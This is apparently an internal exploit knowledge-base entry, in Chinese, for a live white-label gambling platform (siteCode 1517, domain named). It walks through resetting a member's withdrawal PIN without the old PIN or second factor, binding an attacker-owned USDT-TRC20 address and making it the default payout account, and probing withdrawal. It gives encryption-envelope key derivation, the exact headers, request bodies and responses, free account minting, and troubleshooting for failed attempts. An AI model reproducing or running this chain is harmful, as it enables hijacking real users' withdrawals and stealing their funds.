# siteCode=1517：免旧 pin / 免 secondVerify 设提现密码 → 绑自有 TRC20 → 默认出金目的地接管 → cashV3 只剩余额门

## 0. 一句话结论
`POST /hall/api/member/user/security/modifyWithdrawPass` 在 siteCode=1517 上**只认新提现密码**（正文键 `withdraw_pass`，6 位数字）和 `device` 头：不校验旧提现密码，也不校验 `secondVerify` / `loginPass`；**同一请求体重发仍 `code=1`**（101 租户此时会回 1247「安全配置有更新，请再次操作」）。因此持该租户任一有效会员 `session_key` 即可：静默替换提现密码 → 换出 `withdrawalUUID` → `bindCrypto` 绑定攻击者自有 USDT-TRC20 地址 → （必要时 `setdefault`）把该地址设为**默认出金账户** → `cashV3` 只剩「余额」一道门。属出金目的地全链接管（除余额/人工审核外无其它硬门槛）。

叠加该租户 `registermode=3`（注册无任何验证码），「持有一个会话」这一前置本身也是零门槛：任何人都能自铸 at=2 会员号复现全链。

## 1. 前提
- 目标为 WG-lobby 系白标盘：`/hall/api/*` 网关、`siteCode` 区分租户、请求/响应 AES-128-CBC 信封。
- 该租户任一有效会员 `session_key`（平台 SK 无 TTL、不绑设备/UA/入口，泄露即长期可用）。
- 请求头（缺 `device` 或格式不是带横线 UUID → `2006`）：
  - `siteCode: 1517`
  - `currency: CNY`
  - `token: <session_key>`
  - `device: <带横线 UUID>`
  - `x-object-id: {"uid":"<uid>","device":"<同一 UUID>"}`
  - `x-version: 9`
  - `x-data-mode: chipher`
  - `Content-Type: text/plain`
- 信封：`AES-128-CBC`
  - 匿名口（getSysInfo / register / getFastLogin）：`k1 = md5(staticToken + md5(staticToken))[2:18]`
  - 带 token 的业务口：`key = md5(session_key + uid)[:16]`
  - `IV = 5421698523412578`，明文 JSON 补零到 16 字节倍数 → base64；响应同 key 解。
  - 若匿名 k1 打业务口回 1001/2006，改用 session_key+uid 派生的 key。
- **代理陷阱**：`requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则拿到代理错误页会造成假 200（本类目标第一误判来源）。

## 2. 基线：会话可用、身份解析正确
```
POST /hall/api/member/user/info
headers: siteCode:1517 / currency:CNY / token:<sk> / device:<uuid> /
         x-object-id:{"uid":"<uid>","device":"<uuid>"} / x-version:9 / x-data-mode:chipher
body:   <envelope({})>
```
阳性：`HTTP 200 / 172B`
```json
{"code":1,"msg":"返回成功","data":{"realName":"<REDACTED>", "...":"..."}}
```
同时确认该账号 `game_gold=0 / bonus=0 / totalGold=0`。会话无 TTL：距首次验证约 20 分钟再次请求仍 `code=1`。

## 2.0 零成本铸造会话（registermode=3，finding 1692 增量）
```
GET /hall/api/gohal/getSysInfo?now=1&os_type=4&platformType=5&language=zh-CN
  headers: siteCode:1517 / currency:CNY
→ HTTP 200 / 8492B，data.registermode=3，data.token=<staticToken>

POST /hall/api/member/register%0a          # 注意路径尾部 %0a（换行）
  headers: 同上 + x-version:9 / x-data-mode:chipher
  body: <envelope({"loginId":"<uuid>","username":"artex<rand>","accountType":2,
                   "currency":"CNY","pkgId":1,"realName":"ARTEX PROBE","passwd":"<自设>"})>
→ HTTP 200 code=1 data.userId=<uid> session_key=<sk>
```
无图形码、无短信、无邮箱、无邀请码。含义：本条的「持有会员会话」前置在 1517 上是零门槛，判型时不必等真实会员泄露。

## 3. 核心：无旧 pin、无 secondVerify 设置提现密码
```
POST /hall/api/member/user/security/modifyWithdrawPass
body: <envelope({"withdraw_pass":"<NEW_PIN_6DIGIT>"})>
```
阳性：
```
HTTP 200 / 88B
{"code":1,"msg":"返回成功","data":{}}
```
**位移判据（本条与 101 的分水岭，必做）**：把同一路由、同一 body 再发一次 →
- 1517：**仍 HTTP 200 / 88B `code=1`** —— 连「改密」也不要求二次因子；
- 101（对照租户，见 kb 1273）：第二次回 `1247 安全配置有更新，请再次操作`。

> 结论：1517 的 `modifyWithdrawPass` 对旧 pin / loginPass / secondVerify 全不校验，且不分「首设 / 改密」两条路径。

## 4. 换 withdrawalUUID（排除假 200）
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
body: <envelope({"withdrawalPassword":"<NEW_PIN>"})>
```
阳性：`HTTP 200 / 152B`
```json
{"code":1,"msg":"返回成功","data":{"key":"97cd926b-....-....-....-............"}}
```
`data.key` 即后续 `withdrawalUUID`。错 pin 对照应回 `423「提现密码错误，请重新输入」`——证明 pin 真写进了校验字段。

## 5. 绑定攻击者自有 USDT-TRC20 地址
```
POST /hall/api/finance/certify/bindCrypto
body: <envelope({
  "name": "<任意账户名>",
  "account": "<YOUR_TRON_ADDRESS>",
  "accountType": 6,
  "coinType": "USDT",
  "protocol": "TRC-20",
  "address": "<YOUR_TRON_ADDRESS>",
  "submit": true,
  "withdrawalUUID": "<STEP4 的 UUID>"
})>
```
阳性：`HTTP 200 / 684B`
```json
{"code":1,"data":{"id":7358059,"default":1,"account":"<YOUR_TRON_ADDRESS>","accountType":6,
 "withdrawTypeName":"USDT-Trc20","cryptoCurrency":true, ...}}
```
> 1517 上 `account` + `accountType` + `address` 同时给才成功；只给 `{name,coinType,protocol,address}` 的老写法在部分租户（如 101）会出现参数错误，两种契约都试一遍。
> 返回的 `default` 在 1517 上不稳定：finding 1692 新绑即 `default=1`，finding 1390 时为 `0`。不要假设，一律用第 6 步回读确认，必要时补 `setdefault`。

## 6. 双端点回读（防单接口幻觉）
```
POST /hall/api/finance/certify/withdrawAccountInfo
body: <envelope({"withdrawAccountIds":[]})>
→ HTTP 200 / 256B
{"code":1,"data":{"accounts":[
  {"id":"7358059","account":"<YOUR_TRON_ADDRESS>"},
  {"id":"7898187","account":"10118259190805"}]}}
```
服务端逐字符回读攻击者地址，与原有「NO钱包-CNY」（accountType 66）并列返回。

## 6.5 夺取默认出金账户（2026-11-14 实弹补测）
新绑地址若 `default=0`，必须再用 `setdefault` 抢占默认位：
```
POST /hall/api/finance/certify/setdefault
body: <envelope({"id":"7358059","accountType":6})>
→ HTTP 200 / 108B {"code":1,"msg":"返回成功","data":7358059}

POST /hall/api/finance/claim/withdrawAccount
body: <envelope({})>
→ HTTP 200 / 1280B：
   accounts[0] = {"id":7358059,"bankName":"USDT","accountType":6,"cryptoCurrency":true,"default":1,...}
   accounts[1] = {"id":7898187,"bankName":"NO钱包-CNY","accountType":66,"default":0,...}
```
含义：原默认账户的 `default` 由 1 变 0，攻击者 TRC20 地址 `default=1`。此后即使不显式指定账户 id，受害者正常提现也会默认走攻击者地址——这是持久化的出金目的地接管，不是一次性的绑定幻觉。

## 6.6 地址级唯一性 oracle：41050 ≠ 硬门（finding 1692 增量，必读）
同一租户内提现地址对会员**全局唯一**：
- 提交已被他人占用的地址（如既有会员的 `TQbG87…`）→ 恒回 `{"errorCode":41050,"code":0,"msg":"该提现账号，已被其他会员绑定"}`；
- 提交本机离线全新生成、从未提交过任何平台的地址 → `code=1`，`id=7928877`、`default=1`、`accountType=6`、`withdrawTypeName=USDT-Trc20`；
- `withdrawAccountInfo` 逐字符回读同一地址。

判型含义：在 101 / 1579 等租户上遇到 bindCrypto 回 41050 时，**不要判成「该租户关闭了加密地址绑定」**——先换一个真正全新的地址重试，仍 41050 才是硬门（如 `4105100 Withdrawal method not enabled for linking` 才是通道关闭的措辞）。这条把「地址绑定是否开放」变成了一个可判定的 oracle。

## 7. 出金链只剩余额
```
POST /hall/api/finance/certify/cashV3
body: <envelope({
  "money":"1","id":"0","isWallet":false,"passwd":"<NEW_PIN>",
  "twoStepVerifyInfo":null,"withdrawResetBonus":2,
  "authVerify":{},"withdrawToRechargeType":true})>
```
```
正确 pin → HTTP 200 / 80B {"errorCode":41050,"code":0,"msg":"用户提现资金不足"}
错误 pin → {"errorCode":4105423,"code":423,"msg":"提现密码错误，请重新输入"}
money=100 / 100000 同样只回余额不足
```
含义：错误从 423「提现密码错误」位移到 41050「余额不足」，出金链除余额（及平台人工审核/风控）外没有其它硬门槛。

## 8. 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `2006` | 缺 `device` 头或不是带横线 UUID；或信封 key 与端点类型不匹配（匿名 k1 打了业务口） |
| `1001` / 未登录 / 空 data | 信封 key 错（业务口须 `md5(session_key+uid)[:16]`）、uid 与 `x-object-id` 不一致、缺 `x-version:9` / `x-data-mode:chipher` |
| `1247 安全配置有更新` | 该租户保留了二次校验（如 101），本条不适用，改看「secondVerify 被忽略/错 loginPass 仍成功」类条目 |
| `code≠1` 且 88B | 正文键写错：必须是 `withdraw_pass`（下划线，且为 6 位数字） |
| bindCrypto 参数错 | 1517 契约含 `account`/`accountType`/`address`；101 类租户认 `name/coinType/protocol/address`，两套都试 |
| `41050 该提现账号，已被其他会员绑定` | **地址重复**，非通道关闭；换本机全新离线地址重试（见 6.6） |
| `4105100 Withdrawal method not enabled for linking` | 打到了 legacy `/certify/bindWithdrawAccount`，改打 `bindCrypto` |
| 假 200 / 代理页 | 未绕系统代理：`trust_env=False` + `--noproxy '*'` |

## 9. 与既有条目的差异（避免重复造轮子）
| 既有条目 | 覆盖点 | 本条增量 |
|---|---|---|
| `wg-lobby-firstset-withdrawpass-skip-loginpass-bindcrypto-def`（kb 1273，siteCode 101） | 首次设置免 loginPass，重发回 1247，bindCrypto 占 default=1 | 1517 连「改密」也不校验（重发仍 code=1），无 1247 分支 |
| `wg-lobby-modifywithdrawpass-no-old-pin-verifywithdrawpass-fa`（kb 836，siteCode 1619） | 改密不校验旧 pin | 本条额外证明 same-body 重发不被拦、chain 打到 cashV3 余额门、并用 setdefault 夺取默认位 |
| `wg-lobby-2012-modifywithdrawpass-secondverify-unparsed-cashv`（kb 1337，siteCode 2012） | secondVerify 整段被忽略 + cashV3 | 租户不同；本条为 CNY 币种、带 bindCrypto 地址绑定与回读 |
| `wg-lobby-bindcrypto-no-2fa-withdraw-address-bind`（kb 679，siteCode 101） | bindCrypto 无二次验证 | 本条补上「提现密码怎么被单方面设掉」的前置环节 |

## 10. 影响与边界
影响：会话泄露 = 出金密码被静默替换 + 攻击者地址写入收款列表并成为默认出金账户；受害者旧 pin 失效且无从察觉，账户有余额即可被提至攻击者地址。叠加 session_key 无 TTL 与 registermode=3 自助铸号，能力长期有效且可零成本复现。
边界：实证仅在 siteCode=1517 的一台落地域（2qy0ypsko.r5rer4bz.top）；本次持有账号余额为 0（rmbBalance=0、orderListV4 total=0），全程零真实出金、未发起 cashV3，未验证平台人工审核/风控层；`x-object-id` 的 uid 与 token 不一致不会切换身份（回包仍用 token 对应 key 解出本人数据，plaintext 变体回 2006），不能借本入口跨账号接管。